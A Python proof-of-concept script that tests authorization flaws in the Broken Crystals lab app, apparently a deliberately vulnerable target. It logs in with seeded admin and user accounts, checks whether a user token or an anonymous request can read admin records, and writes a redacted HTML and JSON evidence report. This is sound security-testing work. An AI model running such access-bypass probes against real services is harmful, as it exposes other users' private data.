#!/usr/bin/env python3
"""Broken Crystals multi-identity (BOLA/BFLA) PoC.

Logs in as the seeded admin and user accounts, then proves the user token can
read admin-owned data and that some user data is exposed anonymously. Card and
phone values are redacted in the generated evidence.
"""
import argparse
import json
import re
import sys
import time
from pathlib import Path

import requests

HERE = Path(__file__).resolve().parent


def login(base, user):
    r = requests.post(f"{base}/api/auth/login",
                      json={"user": user, "password": user, "op": "basic"},
                      timeout=10)
    token = r.headers.get("authorization") or ""
    if not token:
        raise SystemExit(f"login failed for {user}: {r.status_code} {r.text[:200]}")
    return token


def redact(text):
    text = re.sub(r'("cardNumber"\s*:\s*")[^"]*(")', r'\1[REDACTED]\2', text)
    text = re.sub(r'("phoneNumber"\s*:\s*")[^"]*(")', r'\1[REDACTED]\2', text)
    text = re.sub(r'("password"\s*:\s*")[^"]*(")', r'\1[REDACTED]\2', text)
    return text


def get(base, path, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    return requests.get(base + path, headers=h, timeout=10)


def run(base):
    admin = login(base, "admin")
    user = login(base, "user")
    tests = [
        ("control_owner", "Owner reads own record", "GET",
         "/api/v2/userinfo/admin", admin, 200, "access-control"),
        ("bola_userinfo", "User token reads admin record", "GET",
         "/api/v2/userinfo/admin", user, 200, "access-control"),
        ("control_anon", "Anonymous request is denied", "GET",
         "/api/v2/userinfo/admin", None, 403, "access-control"),
        ("control_tester_own", "Tester reads own record", "GET",
         "/api/v2/userinfo/user", user, 200, "control"),
        ("unauth_fullinfo", "Anonymous full user record", "GET",
         "/api/users/fullinfo/admin", None, 200, "exposure"),
        ("bola_adminpermission", "User reads admin permission flag", "GET",
         "/api/users/one/admin/adminpermission", user, 200, "access-control"),
        ("bola_user_by_id", "User reads admin by numeric id", "GET",
         "/api/users/id/1", user, 200, "access-control"),
    ]
    results = []
    for name, title, method, path, token, expect_status, cls in tests:
        r = get(base, path, token)
        body = redact(r.text)
        hit = r.status_code == expect_status
        results.append({
            "name": name, "title": title, "method": method, "path": path,
            "status": r.status_code, "expected_status": expect_status,
            "confirmed": hit, "class": cls, "evidence": body[:300],
        })
        print(f"[{'HIT' if hit else 'MISS'}] {title}: HTTP {r.status_code}")
        print(f"      {body[:180]}")
    return results


def write_html(results, path, base):
    cards = []
    for item in results:
        cls = "critical" if item["class"] == "access-control" else "high"
        state = "CONFIRMED" if item["confirmed"] else "NOT REPRODUCED"
        cards.append(f"""
        <section class="card {cls}">
          <div class="row"><span class="badge {cls}">{item['class']}</span>
            <strong>{item['title']}</strong><span class="state">{state}</span></div>
          <div class="meta">{item['method']} <code>{item['path']}</code>
            &nbsp; HTTP {item['status']} (expected {item['expected_status']})</div>
          <pre>{item['evidence']}</pre>
        </section>""")
    html = f"""<!doctype html><html><head><meta charset="utf-8">
<title>Broken Crystals authz PoC</title><style>
 body {{background:#101418;color:#e6edf3;font:14px/1.5 system-ui;padding:32px;}}
 h1 {{margin:0 0 4px;}} .sub {{color:#9aa7b4;margin-bottom:20px;}}
 .card {{background:#161b22;border:1px solid #30363d;border-radius:8px;
        padding:14px 16px;margin:12px 0;}}
 .card.critical {{border-left:5px solid #f85149;}}
 .card.high {{border-left:5px solid #d29922;}}
 .row {{display:flex;gap:10px;align-items:center;}}
 .badge {{font-size:11px;font-weight:700;padding:2px 7px;border-radius:4px;
          background:#f85149;color:#fff;}}
 .badge.high {{background:#d29922;color:#000;}}
 .state {{margin-left:auto;color:#3fb950;font-weight:600;font-size:12px;}}
 .meta {{color:#9aa7b4;margin:6px 0;}} code {{color:#79c0ff;}}
 pre {{background:#0d1117;border:1px solid #21262d;border-radius:6px;
       padding:10px;white-space:pre-wrap;margin:8px 0 0;max-height:160px;}}
</style></head><body>
<h1>Broken Crystals — multi-identity authorization</h1>
<div class="sub">Target: {base} &nbsp;|&nbsp; captured {time.strftime('%Y-%m-%d %H:%M:%S')}
 &nbsp;|&nbsp; admin/user seeded lab accounts; card and phone values redacted</div>
{''.join(cards)}</body></html>"""
    Path(path).write_text(html)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:3000")
    ap.add_argument("--html", default=str(HERE / "poc-authz.html"))
    ap.add_argument("--json", default=str(HERE / "poc-authz-results.json"))
    args = ap.parse_args()
    results = run(args.base)
    write_html(results, args.html, args.base)
    Path(args.json).write_text(json.dumps(results, indent=2))
    # The two controls are expected to pass; the four access checks must confirm.
    checks = [r for r in results if not r["name"].startswith("control_")]
    ok = all(r["confirmed"] for r in checks)
    print(f"\nconfirmed {sum(r['confirmed'] for r in checks)}/{len(checks)} access checks")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
